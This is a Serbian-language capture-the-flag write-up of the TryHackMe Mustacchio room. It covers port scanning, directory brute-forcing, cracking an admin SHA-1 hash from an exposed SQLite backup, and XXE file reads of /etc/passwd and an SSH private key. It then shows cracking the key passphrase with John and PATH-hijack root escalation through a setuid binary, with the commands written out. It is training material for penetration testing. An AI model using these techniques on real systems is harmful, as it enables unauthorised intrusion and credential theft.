---
title: "TryHackMe - Mustacchio Writeup"
date: 2025-04-17
categories: [ctf]
tags: [ctf, pentest, nmap, web-security]
description: "Writeup za TryHackMe sobu Mustacchio: brute-force direktorijuma pomoću Gobuster-a, kredencijali pronađeni u SQLite backup fajlu i pristup admin panelu."
image: /assets/2025/THM/Mustacchio/logo.png
alt: "tryhackme wallpaper"
---

Prvi korak u svakom CTF-u ili penetracionom testu je izviđanje. Koristio sam Nmap, skener portova, da utvrdim koji servisi rade na ciljanoj mašini i koji portovi su otvoreni.

```bash
nmap -sV -T4 10.10.20.238
```
`-sV`: Uključuje detekciju verzije servisa. Nmap pokušava da utvrdi koji softver i koja verzija rade na otvorenim portovima.

`-T4`: Postavlja brzinu skeniranja na “Aggressive”, što je dobro za brze rezultate u CTF scenariju gde nije važno ostati neprimećen.

`10.10.20.238`: IP adresa ciljane mašine.

Rezultat je bio sledeći:
```bash
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 7.2p2
80/tcp   open  http    syn-ack ttl 63 Apache httpd 2.4.18
8765/tcp open  http    syn-ack ttl 63 nginx 1.10.3
```
`Port 22 (SSH)`: Secure Shell, moguć udaljeni pristup ako se pronađu kredencijali ili privatni ključ.

`Port 80 (HTTP)`: Klasičan Apache web server; verovatno sajt na kom treba potražiti ranjivosti.

`Port 8765 (HTTP)`: Neuobičajen port na kom radi NGINX, možda interni alat ili admin panel. Vredi ga dublje ispitati fuzzing-om.

Kada smo saznali da rade web servisi, sledeći logičan korak bio je brute-force direktorijuma na sajtu, kako bi se pronašli skriveni resursi kao što su fajlovi, stranice za prijavu, backup-i ili konfiguracioni direktorijumi.

```bash
gobuster dir -u http://10.10.20.238/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

Rezultati:
```bash
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.20.238/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/images               (Status: 301) [Size: 313] [--> http://10.10.20.238/images/]
/custom               (Status: 301) [Size: 313] [--> http://10.10.20.238/custom/]
/fonts                (Status: 301) [Size: 312] [--> http://10.10.20.238/fonts/]
```

Dok sam istraživao `/custom/`, otkrio sam folder `/js/` u kom je bio zanimljiv fajl `users.bak`, za koji se ispostavilo da je SQLite baza. To je potencijalni rudnik zlata za kredencijale!

![Mustacchio ](/assets/2025/THM/Mustacchio/3.png) 

### Pronalaženje kredencijala za admin panel

Preuzeo sam fajl users.bak i proverio njegov tip.

```bash
file users.bak
```
Dobio sam:

```bash
SQLite 3.x database, last written using SQLite version 3034001, file counter 2, database pages 2, cookie 0x1, schema 4, UTF-8, version-valid-for 2
```

Zatim sam ga otvorio pomoću SQLite alata za komandnu liniju:

```bash
sqlite3 users.bak
sqlite> .tables
sqlite> SELECT * FROM users;
```
Rezultat:

```bash
admin|1868e36a6d2b17d4c2745f1659433a54d4bc5f4b
```

Druga kolona je izgledala kao heširana lozinka. Pomoću alata hashid utvrdio sam tip hash-a.

```bash
hashid 1868e36a6d2b17d4c2745f1659433a54d4bc5f4b
Output: SHA-1
```
Da bih došao do lozinke, pokušao sam da je krekujem na sajtu crackstation.

![Mustacchio](/assets/2025/THM/Mustacchio/5.png) 

Na glavnoj web stranici na portu 80 nisam pronašao ništa korisno, izgledala je kao podrazumevana ili prazna Apache stranica. Zato sam odlučio da pogledam servis na portu 8765, na kom prema Nmap-u radi NGINX.

![Mustacchio](/assets/2025/THM/Mustacchio/1.png) 

![Mustacchio](/assets/2025/THM/Mustacchio/2.png) 

Na moje iznenađenje, pronašao sam stranicu za admin prijavu. Setio sam se kredencijala iz fajla users.bak, pokušao da se prijavim i uspelo je! 

![Mustacchio](/assets/2025/THM/Mustacchio/6.png) 

U admin interfejsu je postojao deo za slanje komentara. Pokrenuo sam Burp Suite da presretnem zahtev, a telo zahteva je sadržalo parametar `xml`. Dok sam pregledao HTTP odgovor, nešto sam primetio. 

![Mustacchio](/assets/2025/THM/Mustacchio/7.png)

HTML komentar u izvornom kodu:

```bash
<!-- /auth/dontforget.bak -->
```

To je ukazivalo na potencijalno osetljiv fajl, ali kada sam ga otvorio, bio je beskoristan.

Pažnju mi je privukao drugi HTML komentar:

```bash
Barry, you can now SSH in using your key!
```
Ovo je bio ogroman trag! Nagoveštavao je da drugi korisnik, Barry, ima SSH pristup preko privatnog ključa.

### Testiranje XXE injection-a

Počeo sam da eksperimentišem sa prilagođenim XML payload-ima. Forma je prihvatala XML blok sa tri atributa: `name`, `author` i `comment`.

![Mustacchio](/assets/2025/THM/Mustacchio/8.png)

Vrednosti koje sam uneo, posebno u <name> i <author>, prikazivale su se u odgovoru web stranice. To je potvrdilo da se unos parsira kao XML, pa sam pokušao XXE injection da proverim moguću XXE ranjivost.

[XXE injection](https://portswigger.net/web-security/xxe)

Na osnovu toga sam testirao dobro poznat XXE napad kako bih pokušao da pročitam sistemske fajlove kao što je `/etc/passwd`.

Payload je radio, sadržaj fajla `/etc/passwd` prikazao se u polju <name> na stranici. To je potvrdilo da ranjivost može da se iskoristi.

Odatle sam prešao na čitanje osetljivijih putanja kao što je `/home/barry/.ssh/id_rsa`

![Mustacchio](/assets/2025/THM/Mustacchio/9.png)

Pomoću ovog XXE payload-a direktno sam izvukao user flag iz Barry-jevog home direktorijuma, bez potrebe da se prijavim kao Barry.

![Mustacchio](/assets/2025/THM/Mustacchio/10.png)

### Krekovanje privatnog SSH ključa

U nekom trenutku tokom enumeracije, preko XXE-a ili pregledanja fajlova, pronašao sam privatni SSH ključ: id_rsa.

Da krekujem passphrase ključa:

```bash
ssh2john id_rsa > id_rsa.hash
john id_rsa.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

Rezultat:
```bash
┌──(root㉿vincasec)-[~]
└─# john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
Using default input encoding: UTF-8
Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])
Cost 1 (KDF/cipher [0=MD5/AES 1=MD5/3DES 2=Bcrypt/AES]) is 0 for all loaded hashes
Cost 2 (iteration count) is 1 for all loaded hashes
Will run 2 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
uri------- (id_rsa) 
```
Sada sam imao SSH pristup pomoću privatnog ključa.
```bash
chmod 600 id_rsa
ssh -i id_rsa barry@10.10.20.238
```

### Eskalacija privilegija preko PATH hijacking-a

Kao Barry sam u `/home/joe/` pronašao binarni fajl `live_log` čiji je vlasnik root i koji ima postavljen setuid bit. Setuid dozvola znači da se ovaj fajl izvršava sa privilegijama svog vlasnika, u ovom slučaju root-a, pa je to mogući način za eskalaciju privilegija.

```bash
file live_log

live_log: setuid ELF 64-bit LSB shared object, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, BuildID[sha1]=6c03a68094c63347aeb02281a45518964ad12abe, for GNU/Linux 3.2.0, not stripped
```

```bash
strings live_log

Live Nginx Log Reader
tail -f /var/log/nginx/access.log
```
`tail`: Komanda koja prikazuje kraj (rep) fajla. Sa opcijom -f prati fajl i u realnom vremenu prikazuje svaki novi red koji se doda.

[Tail komanda u Linux-u sa primerima](https://www.geeksforgeeks.org/tail-command-linux-examples/)

`/var/log/nginx/access.log`: Log fajl za NGINX, popularan web server. U njega se upisuje svaki dolazni zahtev, uključujući IP adresu, tip zahteva i statusni kod. Često je koristan za praćenje saobraćaja ili otkrivanje problema.

Zatim sam pokrenuo komandu koja pronalazi sve setuid binarne fajlove na sistemu:

```bash
find / -perm -u=s -type f 2>/dev/null
```
Ova komanda izlistava sve fajlove sa setuid dozvolom (one koji se izvršavaju sa privilegijama vlasnika) i tako sam otkrio da `live_log` može da se izvrši kao root.

Binarni fajl je pokretao `tail`, ali bez apsolutne putanje. To je bila moguća ranjivost, ali sam morao da smislim kako da preuzmem PATH da bi se umesto prave izvršila moja verzija tail-a.

Nakon malo istraživanja i guglanja naišao sam na Path Hijacking Privilege Escalation kao rešenje. Evo kako sam mogao da ga iskoristim:

[Path Hijacking Privilege Escalation - Linux PE.](https://pentesterarchive.github.io/posts/PathHijacking/)

#### Exploit: Path Hijacking

Ideja je bila da napravim malicioznu verziju tail-a koja pokreće bash (shell) umesto pravog tail-a. Pošto live_log poziva tail bez apsolutne putanje (npr. /usr/bin/tail), sistem ga prvo traži u direktorijumima navedenim u promenljivoj okruženja PATH. Izmenom PATH-a mogao sam da obezbedim da se pozove moja verzija tail-a.

Pravljenje malicioznog tail-a:

```bash
cd /tmp
echo "/bin/bash" > tail
chmod +x tail
export PATH=/tmp:$PATH
```

Zatim sam izvršio binarni fajl live_log:
```bash
/home/joe/live_log
```
Pošto je PATH sada bio izmenjen, umesto originalnog se izvršio maliciozni tail, dobio sam root shell i root flag.

```bash
root@mustacchio:/tmp# whoami
root
cd /root
cat root.txt
```

Hvala ti što si odvojio vreme da pročitaš moj writeup. Nadam se da ti je bio od pomoći.



